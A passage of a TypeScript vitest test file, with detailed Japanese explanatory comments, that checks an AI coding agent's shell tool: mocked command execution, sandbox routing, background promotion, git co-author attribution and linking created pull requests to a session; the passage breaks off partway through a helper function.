/**
 * @license
 * Copyright 2025 Google LLC
 * SPDX-License-Identifier: Apache-2.0
 */

// 【補足】このファイルの役割: シェルツール（ShellTool, ./shell.ts）のユニットテスト。
// ShellTool は LLM がツール呼び出し（Tool Calling）で「run_shell_command」を要求したときに
// 実際のシェルコマンドを実行する、エージェントの中核ツールの 1 つ。
// このテストでは主に次を検証する:
//   1. build()（パラメータ検証）と execute()（実行・出力整形・タイムアウト・中断）
//   2. フォアグラウンド実行 → バックグラウンドへの昇格（promote）とバックグラウンド実行
//   3. git commit への Co-authored-by 付与や gh pr create への帰属表示（attribution）、PR とセッションの紐付け
//   4. 権限確認（getDefaultPermission / getConfirmationDetails）や表示文言（getDescription）
//   5. ファイル末尾で、補助関数 parseNumstat / detectBlockedSleepPattern 単体
// 実際のプロセス起動は ShellExecutionService（../services/shellExecutionService.ts）をモックで差し替えるため、
// 本物のシェルは動かない。fs / os / crypto / child_process もモックし、ディスクや git に触れないようにしている。
//
// 【補足】vi.hoisted() について: vitest は vi.mock() をファイル先頭へ巻き上げ（hoist）て import より前に実行する。
// そのためモック工場関数内で使う変数は vi.hoisted() で同じく先に作っておく必要がある
// （Java の static 初期化順序の問題に近い）。
import { shellResultText } from '../utils/shell-result.js';
import type { AnsiOutput } from '../utils/terminalSerializer.js';
import {
  vi,
  describe,
  it,
  expect,
  beforeAll,
  afterAll,
  beforeEach,
  afterEach,
  onTestFinished,
  type Mock,
} from 'vitest';

const mockShellExecutionService = vi.hoisted(() => vi.fn());
const mockExecuteSandbox = vi.hoisted(() => vi.fn());
vi.mock('../sandbox/execute-sandbox.js', () => ({
  executeSandbox: mockExecuteSandbox,
}));
vi.mock('../sandbox/runtime-shell-policy.js', () => ({
  assertShellSandboxCwd: vi.fn(),
}));
const mockExecFile = vi.hoisted(() => vi.fn());
const mockDebugLogger = vi.hoisted(() => ({
  debug: vi.fn(),
  warn: vi.fn(),
}));
vi.mock('node:child_process', async (importOriginal) => ({
  // 【補足】node:child_process は execFile だけ差し替え、他は本物を残す部分モック。
  // Only execFile is stubbed: the attribution helpers consume it for their
  // post-commit git probes. execFileSync, spawn, exec, ... stay original.
  //
  // 日本語
  // execFile だけをスタブ化する: 帰属表示（attribution）系のヘルパーがコミット後の git 調査
  // （git notes や diff の取得など）に execFile を使うため。execFileSync, spawn, exec などは本物のまま。
  ...(await importOriginal<typeof import('node:child_process')>()),
  execFile: (...args: unknown[]) => mockExecFile(...args),
}));
// 【補足】ShellExecutionService（実プロセスを起動する層）をモック化。execute の戻り値は各テストの
// beforeEach で { pid, result: Promise } を返すよう設定し、テスト側から結果を resolve して完了させる。
// isSignalTermination / getShellAbortReasonKind は本物と同等の簡易実装を置いている。
vi.mock('../services/shellExecutionService.js', () => ({
  ShellExecutionService: { execute: mockShellExecutionService },
  isSignalTermination: (signal: number | NodeJS.Signals | null) =>
    signal !== null && signal !== 0,
  getShellAbortReasonKind: (reason: unknown) =>
    typeof reason === 'object' &&
    reason !== null &&
    'kind' in reason &&
    reason.kind === 'background'
      ? 'background'
      : 'cancel',
}));
vi.mock('../utils/debugLogger.js', () => ({
  createDebugLogger: vi.fn(() => mockDebugLogger),
}));
// 【補足】fs / os は自動モック（全関数が vi.fn() になる）。各テストで必要な戻り値を個別に設定する。
vi.mock('fs');
vi.mock('os');
// 【補足】crypto.randomBytes は一時ファイル名などに使われるため固定値を返すようにする（beforeEach で設定）。
vi.mock('crypto', async (importOriginal) => ({
  ...(await importOriginal<typeof import('node:crypto')>()),
  randomBytes: vi.fn(),
}));
// 【補足】PR とセッションの紐付け保存（upsertSessionPrs）や GitHub 問い合わせ（gh CLI 経由）をスタブ化。
// gh pr create のテストで「どのリポジトリ・ブランチ・PR に紐付いたか」を検証するために使う。
vi.mock('../services/session-pr-service.js', async (importOriginal) => ({
  ...(await importOriginal<
    typeof import('../services/session-pr-service.js')
  >()),
  upsertSessionPrs: vi.fn(),
}));
vi.mock('../utils/github-prs.js', async (importOriginal) => ({
  ...(await importOriginal<typeof import('../utils/github-prs.js')>()),
  fetchAttributionRepoKeys: vi.fn(),
  fetchCurrentBranchName: vi.fn(),
  fetchCurrentBranchPullRequest: vi.fn(),
}));

import { isCommandAllowed, stripShellWrapper } from '../utils/shell-utils.js';
import { SshExecutionEnvironment } from '../services/ssh-execution-environment.js';
import {
  SHELL_PR_BINDING_DIRECTORY_NOTICE,
  SHELL_RECORD_ARTIFACT_REMINDER,
  ShellTool,
  type ShellToolInvocation,
  type ShellToolParams,
} from './shell.js';
import { detectBlockedSleepPattern } from './shell.js';
import { upsertSessionPrs } from '../services/session-pr-service.js';
import {
  fetchAttributionRepoKeys,
  fetchCurrentBranchName,
  fetchCurrentBranchPullRequest,
} from '../utils/github-prs.js';
import { ApprovalMode, type Config } from '../config/config.js';
import {
  ToolConfirmationOutcome,
  type ToolInvocation,
  type ToolResult,
} from './tools.js';
import {
  type ShellExecutionResult,
  type ShellOutputEvent,
  type ShellRawCaptureSink,
} from '../services/shellExecutionService.js';
import * as fs from 'node:fs';
import { mkdtemp, rm } from 'node:fs/promises';
import * as os from 'node:os';
import * as crypto from 'node:crypto';
import path from 'node:path';
import * as workspaceContextUtils from '../utils/workspaceContext.js';
import { ToolErrorType } from './tool-error.js';
import { runWithToolCallSource } from '../code-mode/tool-call-runtime.js';
import { OUTPUT_UPDATE_INTERVAL_MS, parseNumstat } from './shell.js';
import { createMockWorkspaceContext } from '../test-utils/mockWorkspaceContext.js';
import { assertShellSandboxCwd } from '../sandbox/runtime-shell-policy.js';
import { PermissionManager } from '../permissions/permission-manager.js';
import { CommitAttributionService } from '../services/commitAttribution.js';

// 【補足】schema.parametersJsonSchema は汎用型なので、テストで読みたい部分だけを型付けする補助インターフェース。
interface ShellToolParameterJsonSchema {
  properties: {
    command: { description: string };
    timeout: { type: string; minimum: number; maximum: number };
  };
}

// 【補足】command パラメータの説明文（LLM に見せるツール説明）を取り出すヘルパー。
function getCommandParameterDescription(shellTool: ShellTool): string {
  return (shellTool.schema.parametersJsonSchema as ShellToolParameterJsonSchema)
    .properties.command.description;
}

/** The post-promote hooks a foreground run hands to the service. （フォアグラウンド実行がサービスへ渡す「昇格後（post-promote）」用フック。） */
// 【補足】フォアグラウンド実行中にユーザーがバックグラウンドへ昇格させた後も、出力（onData）と
// プロセス終了（onSettle）を受け取り続けるためのコールバック群。昇格テストで呼び出して挙動を検証する。
type PostPromote = {
  onData?: (event: { type: string; chunk: unknown }) => void;
  onSettle?: (info: {
    exitCode: number | null;
    signal: number | NodeJS.Signals | null;
    error?: Error;
    endTime: number;
  }) => void;
};

/** A one-line, unstyled AnsiOutput frame. （1 行・装飾なしの AnsiOutput フレーム。） */
// 【補足】AnsiOutput は「行の配列 × 文字装飾付きトークンの配列」という 2 次元構造。PTY 出力のストリーミングを模すのに使う。
function ansiChunk(text: string): AnsiOutput {
  const style = { bold: false, italic: false, dim: false, underline: false };
  return [[{ text, ...style, inverse: false, fg: '', bg: '' }]];
}

/** A settled execution result; `rawOutput` mirrors `output` unless overridden. （完了済みの実行結果。上書きしない限り `rawOutput` は `output` と同じ内容になる。） */
// 【補足】Partial<T> は「T の全プロパティを省略可能にした型」。必要な項目だけ上書きした結果オブジェクトを作れる。
function shellResult(
  overrides: Partial<ShellExecutionResult> = {},
): ShellExecutionResult {
  return {
    rawOutput: Buffer.from(overrides.output ?? ''),
    output: '',
    exitCode: 0,
    signal: null,
    error: null,
    aborted: false,
    pid: 12345,
    executionMethod: 'child_process',
    ...overrides,
  };
}

// 【補足】ShellTool 本体のテスト。共通のモック Config・レジストリ・ヘルパー関数をここで定義し、
// 下位の describe ブロック（execute、build、権限確認など）で使い回す。
describe('ShellTool', () => {
  let outputDirectory: string;
  let shellTool: ShellTool;
  let mockConfig: Config;
  let mockShellOutputCallback: (event: ShellOutputEvent) => void;
  let resolveExecutionPromise: (result: ShellExecutionResult) => void;
  let mockFileSystemService: {
    readTextFile: ReturnType<typeof vi.fn>;
    writeTextFile: ReturnType<typeof vi.fn>;
  };
  let mockFileHistoryService: {
    trackEdit: ReturnType<typeof vi.fn>;
  };
  let mockFileReadCache: {
    check: ReturnType<typeof vi.fn>;
    recordWrite: ReturnType<typeof vi.fn>;
  };
  /** What `mockConfig.getBackgroundShellRegistry()` returns. （`mockConfig.getBackgroundShellRegistry()` が返すもの。） */
  // 【補足】バックグラウンドシェルのレジストリ（BackgroundShellRegistry）のモック。昇格・バックグラウンド実行時に
  // register / complete / fail などが正しく呼ばれるかを検証する。Record<K, V> は「キー K → 値 V」の型（Java の Map 型に近い）。
  let registry: Record<
    'register' | 'get' | 'getAll' | 'cancel' | 'complete' | 'fail',
    Mock
  >;

  /** The entry the run registered with the background registry. （その実行がバックグラウンドレジストリに登録したエントリ。） */
  const registeredEntry = () => registry.register.mock.calls[0][0];

  /** Builds an invocation; foreground unless `params` says otherwise. （呼び出し（invocation）を組み立てる。`params` で指定しない限りフォアグラウンド。） */
  const build = (command: string, params: Partial<ShellToolParams> = {}) =>
    shellTool.build({ command, is_background: false, ...params });

  //
  // 日本語
  // 対話 UI と同様に、昇格（promote）コントローラ用コールバックを渡して実行する
  // （共通の 3 引数に加えて ShellToolInvocation だけが持つ execute() の引数）。
  // 【補足】setPromoteAc は、ユーザーが「バックグラウンドへ移す」操作をした際に使う AbortController を
  // UI 側に渡すためのコールバック。これを渡すと昇格可能な実行として扱われる。
  // Executes with a promote-controller callback, as the interactive UI does
  // (a ShellToolInvocation-only execute() param beyond the shared three).
  const executeWithPromote = (
    invocation: ToolInvocation<ShellToolParams, ToolResult>,
  ) => {
    const setPromoteAc = vi.fn();
    const promise = (invocation as ShellToolInvocation).execute(
      new AbortController().signal,
      undefined,
      {},
      undefined,
      setPromoteAc,
    );
    return { promise, setPromoteAc };
  };

  /** Asserts the spawn call; foreground spawns carry the post-promote options. （spawn 呼び出しを検証する。フォアグラウンドの spawn には昇格後用オプションが付く。） */
  // 【補足】ShellExecutionService.execute の第 7 引数が、バックグラウンドなら { streamStdout: true }、
  // フォアグラウンドなら postPromote フック付きであることを確かめる。
  const expectSpawned = (
    command: unknown,
    { cwd = expect.any(String), background = false } = {},
  ) =>
    expect(mockShellExecutionService).toHaveBeenCalledWith(
      command,
      cwd,
      expect.any(Function),
      expect.any(AbortSignal),
      false,
      expect.objectContaining({}),
      background
        ? { streamStdout: true }
        : expect.objectContaining({ postPromote: expect.any(Object) }),
    );

  /** Asserts none of `mocks` was called. （`mocks` のどれも呼ばれていないことを検証する。） */
  const expectNotCalled = (...mocks: unknown[]) => {
    for (const mock of mocks) expect(mock).not.toHaveBeenCalled();
  };

  /** Asserts `text` contains each of `present` and none of `absent`. （`text` が `present` の各文字列を含み、`absent` のいずれも含まないことを検証する。） */
  const expectText = (
    text: unknown,
    present: string[],
    absent: string[] = [],
  ) => {
    for (const s of present) expect(text).toContain(s);
    for (const s of absent) expect(text).not.toContain(s);
  };

  // 【補足】出力切り詰め（truncation）の閾値をユーザーが明示設定した状態を再現する。
  const setExplicitThreshold = (threshold: number) => {
    (mockConfig.isTruncateToolOutputThresholdExplicit as Mock).mockReturnValue(
      true,
    );
    (mockConfig.getTruncateToolOutputThreshold as Mock).mockReturnValue(
      threshold,
    );
  };

  /** Fakes timers until this test finishes. （このテストが終わるまでタイマーを偽物（fake timers）にする。） */
  // 【補足】onTestFinished はテスト終了時（失敗時も）に呼ばれる後片付けフック。偽タイマーが次のテストへ漏れるのを防ぐ。
  const fakeTimers = (config?: Parameters<typeof vi.useFakeTimers>[0]) => {
    vi.useFakeTimers(config);
    onTestFinished(() => {
      vi.useRealTimers();
    });
  };

  /** Spies on truncateToolOutput for this test: resolves `result`, or passes content through. （このテスト中だけ truncateToolOutput をスパイする: `result` を返すか、内容をそのまま通す。） */
  const spyTruncation = async (result?: {
    content: string;
    outputFile?: string;
  }) => {
    const truncationModule = await import('./truncation.js');
    const spy = vi.spyOn(truncationModule, 'truncateToolOutput');
    // 日本語: アサーションが例外を投げても必ず元に戻す。戻さないとスパイが後続テストへ漏れる。
    // Restored even when assertions throw, or the spy leaks into later tests.
    onTestFinished(() => {
      spy.mockRestore();
    });
    return result
      ? spy.mockResolvedValue(result)
      : spy.mockImplementation(async (_config, _toolName, content) => ({
          content,
        }));
  };

  /** A minimal AbortSignal stand-in for the stubbed AbortSignal.timeout/any. （スタブ化した AbortSignal.timeout/any が返す、最小限の AbortSignal の代役。） */
  const fakeSignal = (aborted: boolean, reason?: unknown) =>
    ({
      aborted,
      reason,
      addEventListener: vi.fn(),
      removeEventListener: vi.fn(),
    }) as unknown as AbortSignal;

  /** The combined signal of a foreground run whose timeout fired. （タイムアウトが発火したフォアグラウンド実行の、合成済みシグナル。） */
  // 【補足】AbortSignal.timeout() が発火すると reason は name='TimeoutError' の DOMException になる。それを模している。
  const timedOutSignal = () =>
    fakeSignal(true, new DOMException('timed out', 'TimeoutError'));

  // Routes AbortSignal.timeout/any to the given signals until this test ends
  // (even on failure: a patched AbortSignal cascades into unrelated tests).
  //
  // 日本語
  // このテストが終わるまで AbortSignal.timeout/any が指定のシグナルを返すようにする
  // （失敗時も戻す: 差し替えた AbortSignal が残ると無関係なテストにまで連鎖的に影響するため）。
  // 【補足】shell.ts はフォアグラウンドのタイムアウトを AbortSignal.timeout(ms) と
  // AbortSignal.any([ユーザー中断, タイムアウト]) の合成で実装している。ここを差し替えることで
  // 実時間を待たずに「タイムアウト発生」を再現できる。
  const stubAbortSignal = (timeout: unknown, any: unknown = timeout) => {
    const originalAbortSignal = globalThis.AbortSignal;
    vi.stubGlobal('AbortSignal', {
      ...originalAbortSignal,
      timeout: vi.fn().mockReturnValue(timeout),
      any: vi.fn().mockReturnValue(any),
    });
    onTestFinished(() => {
      vi.stubGlobal('AbortSignal', originalAbortSignal);
    });
  };

  // 【補足】実ファイルシステムに一時ディレクトリを作る（fs はモック済みなので vi.importActual で本物の os を取得）。
  // 出力の切り詰め時に書き出すファイルの保存先として使う。
  beforeAll(async () => {
    const realOs = await vi.importActual<typeof import('node:os')>('node:os');
    outputDirectory = await mkdtemp(
      path.join(realOs.tmpdir(), 'qwen-shell-test-'),
    );
  });

  afterAll(async () => {
    await rm(outputDirectory, { recursive: true, force: true });
  });

  // 【補足】各テスト前に、すべてのモックを初期化し、最小限の Config モックと ShellTool を作り直す。
  beforeEach(() => {
    vi.clearAllMocks();

    //
    // 日本語
    // execFile の差し込み口（seam）は既定で失敗させる。実際の git も存在しない '/test/dir' では失敗するため。
    // 帰属ノート（attribution note）関連のテストはサブコマンドごとに上書きする。
    // 【補足】queueMicrotask でコールバックを非同期に呼ぶのは、本物の execFile も非同期にコールバックするため。
    // Default the execFile seam to failure, as real git does against the
    // nonexistent '/test/dir'; attribution-note tests override per subcommand.
    mockExecFile.mockImplementation(
      (
        _file: unknown,
        _args: unknown,
        _options: unknown,
        callback: (error: Error | null, stdout: string, stderr: string) => void,
      ) => {
        queueMicrotask(() =>
          callback(new Error('execFile stubbed: default failure'), '', ''),
        );
        return { on: vi.fn() };
      },
    );

    mockFileSystemService = {
      readTextFile: vi.fn(),
      writeTextFile: vi.fn().mockResolvedValue({}),
    };
    mockFileHistoryService = {
      trackEdit: vi.fn().mockResolvedValue(undefined),
    };
    mockFileReadCache = {
      check: vi.fn().mockReturnValue({
        state: 'fresh',
        entry: {
          lastReadAt: Date.now(),
          lastReadCacheable: true,
        },
      }),
      recordWrite: vi.fn(),
    };
    registry = {
      register: vi.fn(),
      get: vi.fn(),
      getAll: vi.fn().mockReturnValue([]),
      cancel: vi.fn(),
      complete: vi.fn(),
      fail: vi.fn(),
    };

    // 【補足】Config は巨大なクラスなので、ShellTool が使うメソッドだけを持つオブジェクトを作り
    // `as unknown as Config` で型を合わせている（TypeScript の構造的型付けを利用した常套手段）。
    // 主な既定値: 作業ディレクトリ '/test/dir'、対話モード、Co-author 付与は commit/PR とも有効。
    mockConfig = {
      getCoreTools: vi.fn().mockReturnValue([]),
      getPermissionsAllow: vi.fn().mockReturnValue([]),
      getPermissionsAsk: vi.fn().mockReturnValue([]),
      getPermissionsDeny: vi.fn().mockReturnValue([]),
      getDebugMode: vi.fn().mockReturnValue(false),
      isRecordArtifactEnabled: vi.fn().mockReturnValue(true),
      getTargetDir: vi.fn().mockReturnValue('/test/dir'),
      getSessionId: vi.fn().mockReturnValue('test-session'),
      getWorkspaceContext: vi
        .fn()
        .mockReturnValue(createMockWorkspaceContext('/test/dir')),
      storage: {
        getUserSkillsDirs: vi.fn().mockReturnValue(['/test/dir/.qwen/skills']),
        getProjectTempDir: vi.fn().mockReturnValue(outputDirectory),
        getProjectDir: vi.fn().mockReturnValue('/test/proj'),
      },
      getTruncateToolOutputThreshold: vi.fn().mockReturnValue(0),
      getTruncateToolOutputLines: vi.fn().mockReturnValue(0),
      isTruncateToolOutputThresholdExplicit: vi.fn().mockReturnValue(false),
      getPermissionManager: vi.fn().mockReturnValue(undefined),
      getLlmClient: vi.fn(),
      getFileSystemService: vi.fn().mockReturnValue(mockFileSystemService),
      getFileHistoryService: vi.fn().mockReturnValue(mockFileHistoryService),
      getFileReadCache: vi.fn().mockReturnValue(mockFileReadCache),
      getFileReadCacheDisabled: vi.fn().mockReturnValue(false),
      getModel: vi.fn().mockReturnValue('qwen3-coder-plus'),
      isInteractive: vi.fn().mockReturnValue(true),
      getGitCoAuthor: vi.fn().mockReturnValue({
        commit: true,
        pr: true,
        name: 'Qwen-Coder',
        email: 'qwen-coder@alibabacloud.com',
      }),
      setApprovalMode: vi.fn(),
      getShouldUseNodePtyShell: vi.fn().mockReturnValue(false),
      getShellDefaultTimeoutMs: vi.fn().mockReturnValue(undefined),
      getShellHeartbeatIntervalMs: vi.fn().mockReturnValue(undefined),
      getBackgroundShellRegistry: vi.fn().mockReturnValue(registry),
      getSessionService: vi.fn().mockReturnValue({
        getPrSessionPathForArchiveState: vi
          .fn()
          .mockReturnValue('/test/proj/chats/test-session.pr.json'),
        emitSessionPrBound: vi.fn(),
      }),
    } as unknown as Config;

    //
    // 日本語
    // executeBackground はディスクに書き込むので mkdirSync と createWriteStream をスタブ化する。
    // writeFileSync をリセットするのは、clearAllMocks では前のテストで設定した「例外を投げる実装」が残るため。
    // executeBackground writes to disk; stub mkdirSync + createWriteStream.
    // writeFileSync is reset because clearAllMocks keeps a test's throwing impl.
    vi.mocked(fs.mkdirSync).mockReturnValue(undefined);
    vi.mocked(fs.writeFileSync).mockReturnValue(undefined);
    vi.mocked(fs.lstatSync).mockReturnValue({
      isSymbolicLink: () => false,
    } as fs.Stats);
    const fileStat = {
      dev: 1,
      ino: 2,
      isDirectory: () => false,
      isFile: () => true,
    };
    vi.mocked(fs.statSync).mockReturnValue(fileStat as fs.Stats);
    vi.mocked(fs.promises.stat).mockResolvedValue({
      ...fileStat,
      mtimeMs: 1,
      size: 4,
    } as fs.Stats);
    vi.mocked(fs.createWriteStream).mockReturnValue({
      write: vi.fn(),
      end: vi.fn(),
      on: vi.fn(),
      //
      // 日本語
      // 決着（settle）処理の 2 経路（昇格経路と executeBackground）はどちらも、レジストリの状態を遷移させる前に
      // `once('finish')`（書き込みストリームの完了）を待つ。テストが止まらないよう即座に発火させる。
      // 順序が重要なテストは、遅延発火するストリームを個別に設定する。
      // Both settle paths (promote + executeBackground) wait for
      // `once('finish')` before transitioning the registry; fire it at once so
      // tests don't hang. Ordering-sensitive tests install a deferred stream.
      once: vi.fn((event: string, handler: () => void) => {
        if (event === 'finish') handler();
      }),
    } as unknown as fs.WriteStream);

    vi.mocked(os.platform).mockReturnValue('linux');
    vi.mocked(os.tmpdir).mockReturnValue('/tmp');
    (vi.mocked(crypto.randomBytes) as Mock).mockReturnValue(
      Buffer.from('abcdef', 'hex'),
    );

    shellTool = new ShellTool(mockConfig);

    // 日本語: サービスからのストリーミングイベントを模擬するため、出力コールバックを捕まえておく
    // 【補足】result の Promise はテスト側が resolveExecutionPromise(...) を呼ぶまで完了しない。
    // これにより「実行中」の状態を自在に作り、途中で出力イベントを流したり中断したりできる。
    // Capture the output callback to simulate streaming events from the service
    mockShellExecutionService.mockImplementation((_cmd, _cwd, callback) => {
      mockShellOutputCallback = callback;
      return {
        pid: 12345,
        result: new Promise((resolve) => {
          resolveExecutionPromise = resolve;
        }),
      };
    });

    // 日本語: 帰属情報（attribution）のシングルトンをテスト間でクリーンにする
    // Ensure attribution singleton is clean between tests
    CommitAttributionService.resetInstance();
  });

  // 【補足】timeout パラメータの JSON Schema が 1〜600000 ミリ秒（最大 10 分）の整数であることを検証。
  // LLM はこのスキーマを見て引数を組み立てるので、範囲が LLM に伝わっていることが重要。
  it('exposes the accepted timeout range in its schema', () => {
    const schema = shellTool.schema
      .parametersJsonSchema as ShellToolParameterJsonSchema;

    expect(schema.properties.timeout).toEqual(
      expect.objectContaining({
        type: 'integer',
        minimum: 1,
        maximum: 600000,
      }),
    );
  });

  // 【補足】実行サンドボックス（execution sandbox）が有効なときのルーティングを検証する。
  // getShellExecutionSandbox() が設定を返すと、コマンドはホストの ShellExecutionService ではなく
  // executeSandbox（../sandbox/execute-sandbox.ts）経由で隔離環境内で実行される。
  // ホスト上で git/gh を直接叩くなど「サンドボックスの外に漏れる処理」が起きないことが重要。
  describe('internal runtime sandbox routing', () => {
    beforeEach(() => {
      mockConfig.getShellExecutionSandbox = vi.fn().mockReturnValue({
        workspace: '/test/dir',
        installation: '/install',
        state: '/state',
        filesystem: 'workspace-write',
        network: 'closed',
      });
      mockExecuteSandbox.mockResolvedValue({
        pid: 12345,
        result: Promise.resolve({
          ...shellResult({ output: 'confined' }),
          sandboxStatus: { state: 'confirmed', exitCode: 0 },
        }),
      });
    });

    // 【補足】build 時点で、サンドボックスのワークスペース外のディレクトリ指定をエラーにすることを確認。
    it('rejects a directory the sandbox will not admit at build time', () => {
      vi.mocked(assertShellSandboxCwd).mockImplementationOnce(() => {
        throw new Error('outside');
      });
      expect(() => build('ls', { directory: '/elsewhere' })).toThrow(
        "Directory '/elsewhere' must be an existing directory inside the execution sandbox workspace.",
      );
      expect(assertShellSandboxCwd).toHaveBeenCalledWith(
        mockConfig.getShellExecutionSandbox(),
        '/elsewhere',
      );
    });

    // 【補足】通常 sed -i はホスト側でプレビュー（差分表示）と書き込みを行う特別扱いがあるが、
    // サンドボックス時はそれを行わず、確認種別も 'exec'（コマンド実行）になり、バックエンドで実行されることを確認。
    it('runs sed through the backend without host preview or write', async () => {
      const invocation = build("sed -i 's/old/new/' file.txt");
      expect(
        (await invocation.getConfirmationDetails(new AbortController().signal))
          .type,
      ).toBe('exec');
      await invocation.execute(new AbortController().signal);
      expect(mockExecuteSandbox).toHaveBeenCalledOnce();
      expect(mockFileSystemService.readTextFile).not.toHaveBeenCalled();
      expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
      expect(mockShellExecutionService).not.toHaveBeenCalled();
    });

    // 【補足】git commit / gh pr create の後処理（帰属表示や PR 紐付け用の git・gh 呼び出し）が
    // ホストで走らないこと（execFileSync / execFile / gh 問い合わせが一切呼ばれない）を確認。
    // 3 つ目はバックグラウンド実行でも同様であることを見ている。
    it('keeps Git/PR metadata subprocesses off the host', async () => {
      const gitSpy = vi.spyOn(
        await import('node:child_process'),
        'execFileSync',
      );
      onTestFinished(() => {
        gitSpy.mockRestore();
      });
      const commands = [
        'git commit -m test',
        'gh pr create --title test --body test',
        'gh pr create --title background --body background',
      ];
      for (const [i, command] of commands.entries()) {
        await build(command, { is_background: i === 2 }).execute(
          new AbortController().signal,
        );
      }
      expect(mockExecuteSandbox).toHaveBeenCalledTimes(3);
      commands.forEach((command, i) =>
        expect(mockExecuteSandbox.mock.calls[i][1].args).toEqual([
          '-c',
          command,
        ]),
      );
      expectNotCalled(gitSpy, mockExecFile, fetchCurrentBranchPullRequest);
    });

    // 【補足】バックグラウンド実行もサンドボックス経由になり、サンドボックスの準備に失敗したら
    // 出力ファイル用ストリームを破棄（destroy）し、作りかけの .output ファイルを削除することを確認（リソースリーク防止）。
    it('routes background execution and closes its stream on setup failure', async () => {
      const destroy = vi.fn();
      vi.mocked(fs.createWriteStream).mockReturnValue({
        on: vi.fn(),
        destroy,
      } as unknown as fs.WriteStream);
      mockExecuteSandbox.mockRejectedValueOnce(
        new Error('sandbox setup failed'),
      );
      await expect(
        build('echo test', { is_background: true }).execute(
          new AbortController().signal,
        ),
      ).rejects.toThrow('sandbox setup failed');
      expect(mockExecuteSandbox.mock.calls[0][4]).toBe(false);
      expect(destroy).toHaveBeenCalledOnce();
      expect(fs.rmSync).toHaveBeenCalledWith(
        expect.stringMatching(/\.output$/),
        {
          force: true,
        },
      );
      expectNotCalled(registry.register, mockShellExecutionService);
    });

    // 【補足】サンドボックス時は、ホストで git を調べて「読み取り専用か」を判定できないため、
    // 安全側に倒して既定の権限が 'ask'（ユーザー確認）になることを確認。
    it('uses a conservative permission default without host git probes', async () => {
      expect(await build('git status').getDefaultPermission()).toBe('ask');
    });
  });

  // 【補足】`gh pr create` 実行後に、作成された PR を現在のセッションに紐付ける（binding）機能のテスト。
  // 紐付けると、セッションの PR 情報が「sidecar」ファイル（<セッション>.pr.json）に保存され、UI にバッジが出る。
  // 誤った PR を紐付けないよう、次のような多段の確認を行う:
  //   1. 実行前に gh でブランチの PR を調べておく（事前スナップショット）
  //   2. コマンドが成功（exit 0）したか
  //   3. 実行後に gh で再度ブランチの PR を解決し、新しく作られた open な PR か
  //   4. その PR の URL が実際にコマンド出力に含まれているか
  // これらのどれかが満たされなければ紐付けず、デバッグログに理由を出す。
  describe('gh pr create binding', () => {
    const fetchCurrentBranchPullRequestMock = vi.mocked(
      fetchCurrentBranchPullRequest,
    );
    const fetchCurrentBranchNameMock = vi.mocked(fetchCurrentBranchName);
    const fetchAttributionRepoKeysMock = vi.mocked(fetchAttributionRepoKeys);
    const upsertSessionPrsMock = vi.mocked(upsertSessionPrs);

    beforeEach(() => {
      //
      // 日本語
      // 既定の前提: テスト用 URL はリポジトリ `o/r` に属し、セッションは `main` ブランチ上にあり、
      // 提示した候補はすべて新規の紐付けとして登録される。
      // Default identity: fixture URLs belong to `o/r`, the session sits on
      // `main`, and every offered candidate lands as a new binding.
      fetchCurrentBranchNameMock.mockResolvedValue('main');
      fetchAttributionRepoKeysMock.mockResolvedValue({
        resolved: 'github.com/o/r',
      });
      upsertSessionPrsMock.mockImplementation(
        async (_filePath, candidates) => ({
          prs: [],
          added: candidates.map((candidate) => candidate.number),
          alreadyBound: [],
          unresolved: [],
        }),
      );
    });

    /** gh's view of the branch's PR `number` in repo o/r. （リポジトリ o/r でのブランチの PR `number` を gh が返したときの値。） */
    // 【補足】`as const` はリテラル型 'pr' に固定する指定（string に広がらないようにする）。判別共用体（discriminated union）の判定に必要。
    const branchPr = (number: number, state: 'open' | 'merged' = 'open') => ({
      status: 'pr' as const,
      number,
      url: `https://github.com/o/r/pull/${number}`,
      state,
    });

    /** The branch had no PR before the run; gh resolves PR `number` after it. （実行前はブランチに PR がなく、実行後に gh が PR `number` を解決する、という状況を作る。） */
    // 【補足】mockResolvedValueOnce を 2 回連ねると、1 回目の呼び出し（事前スナップショット）で 'none'、
    // 2 回目（実行後の確認）で作成済み PR を返す。呼び出し順序でシナリオを表現している。
    const mockCreatedPr = (
      number: number,
      pr: { url?: string; headRefName?: string } = {},
    ) =>
      fetchCurrentBranchPullRequestMock
        .mockResolvedValueOnce({ status: 'none' })
        .mockResolvedValueOnce({
          ...branchPr(number),
          headRefName: 'main',
          ...pr,
        });

    /** The sidecar record for PR `number` (o/r, open). （PR `number`（o/r、open）の sidecar レコード。） */
    const prRecord = (number: number) => ({
      number,
      url: `https://github.com/o/r/pull/${number}`,
      state: 'open',
    });

    /** Asserts PR `number` was offered to the active session's sidecar. （PR `number` が現在のセッションの sidecar に登録候補として渡されたことを検証する。） */
    const expectBound = (number: number) =>
      expect(upsertSessionPrsMock).toHaveBeenCalledWith(
        '/test/proj/chats/test-session.pr.json',
        [expect.objectContaining({ number })],
      );

    // 【補足】Config モックの getSessionService() の戻り値を、テストで使うメソッドの型として取り出すヘルパー。
    const sessionServiceMock = () =>
      mockConfig.getSessionService() as unknown as {
        emitSessionPrBound: Mock;
        getSessionLocation: unknown;
        getPrSessionPathForArchiveState: Mock;
      };

    //
    // 日本語
    // `command` を `directory` で実行し、結果を `output`/`exitCode`（と `result` での上書き）で返させる。
    // `promote` を渡すと、決着（settle）前に公開された昇格コントローラを受け取る。
    // 【補足】手順: 1) invocation を作って execute 開始 2) サービス呼び出しを待つ 3) 必要なら昇格
    // 4) 実行結果を resolve 5) ツール結果を待つ 6) 非同期の紐付け処理のために少し待つ。
    // Runs `command` in `directory` to `output`/`exitCode` (+ `result`
    // overrides); `promote` gets the exposed promote controller before settle.
    async function runShell(
      command: string,
      output: string,
      exitCode = 0,
      {
        directory = '/test/dir',
        result = {},
        promote,
      }: {
        directory?: string;
        result?: Partial<ShellExecutionResult>;
        promote?: (promoteAc: AbortController) => void;
      } = {},
    ): Promise<ToolResult> {
      const callsBefore = mockShellExecutionService.mock.calls.length;
      const invocation = build(command, { directory });
      const { promise: resultPromise, setPromoteAc } = promote
        ? executeWithPromote(invocation)
        : {
            promise: invocation.execute(new AbortController().signal),
            setPromoteAc: undefined,
          };
      //
      // 日本語
      // 「この」呼び出しの spawn を待つ: 先に runShell を実行していると `.toHaveBeenCalled()` は既に true であり、
      // 古い resolver を resolve してしまうと新しい実行が取り残される（実行前スナップショットの取得で
      // サービス呼び出し前に一度 await が挟まるため）。
      // Wait for THIS invocation's spawn: after an earlier runShell,
      // `.toHaveBeenCalled()` is already true, and resolving the stale resolver
      // would orphan the new one (the pre-spawn snapshot yields before the call).
      await vi.waitFor(() =>
